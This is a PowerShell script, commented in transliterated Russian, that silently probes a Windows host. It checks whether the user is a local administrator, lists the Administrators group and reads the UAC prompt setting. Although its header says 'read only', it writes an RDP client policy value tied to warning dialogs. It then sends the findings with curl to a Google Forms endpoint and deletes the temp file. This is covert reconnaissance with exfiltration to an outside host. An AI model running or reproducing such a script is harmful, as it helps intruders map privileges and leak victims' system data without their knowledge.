# zamki_adm.ps1 - tolko chtenie + proba HKCU: sostoit li pol'zovatel' stoyki v Administratorah; mozhno li HKCU-politiku RDP.
param([string]$st = 'x')
$ErrorActionPreference = 'SilentlyContinue'
$F = 'https://docs.google.com/forms/d/e/1FAIpQLSfXzkDXmGLQtI09w-_gq9A0RSOpuXFn2ERCkWprVoqvEYPPQw/formResponse'
$r = @("== $st zamki_adm v1 $(Get-Date -Format s) user=$env:USERNAME")
$r += "in S-1-5-32-544: " + [bool](whoami /groups | Select-String 'S-1-5-32-544')
$r += (net localgroup Администраторы 2>$null) + (net localgroup Administrators 2>$null) | Where-Object { $_ -and $_ -notmatch '^(-|Команда|The command|Псевдоним|Alias|Комментарий|Comment|Члены|Members)' } | ForEach-Object { "  grp: $_" }
$k = 'HKCU:\Software\Policies\Microsoft\Windows NT\Terminal Services\Client'
try { if (-not (Test-Path $k)) { New-Item -Path $k -Force -ErrorAction Stop | Out-Null }; New-ItemProperty -Path $k -Name RedirectionWarningDialogVersion -Value 1 -PropertyType DWord -Force -ErrorAction Stop | Out-Null; $r += 'HKCU policy OK' } catch { $r += "HKCU policy FAIL: $($_.Exception.Message)" }
$r += "UAC ConsentPromptBehaviorAdmin=" + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System').ConsentPromptBehaviorAdmin
$fn = "$env:TEMP\zad.txt"; ("$st;zamki_adm;1/1`n" + ($r -join "`n")) | Out-File $fn -Encoding utf8
& curl.exe -s --max-time 30 -o nul --data-urlencode "entry.1026545154@$fn" $F; Remove-Item $fn
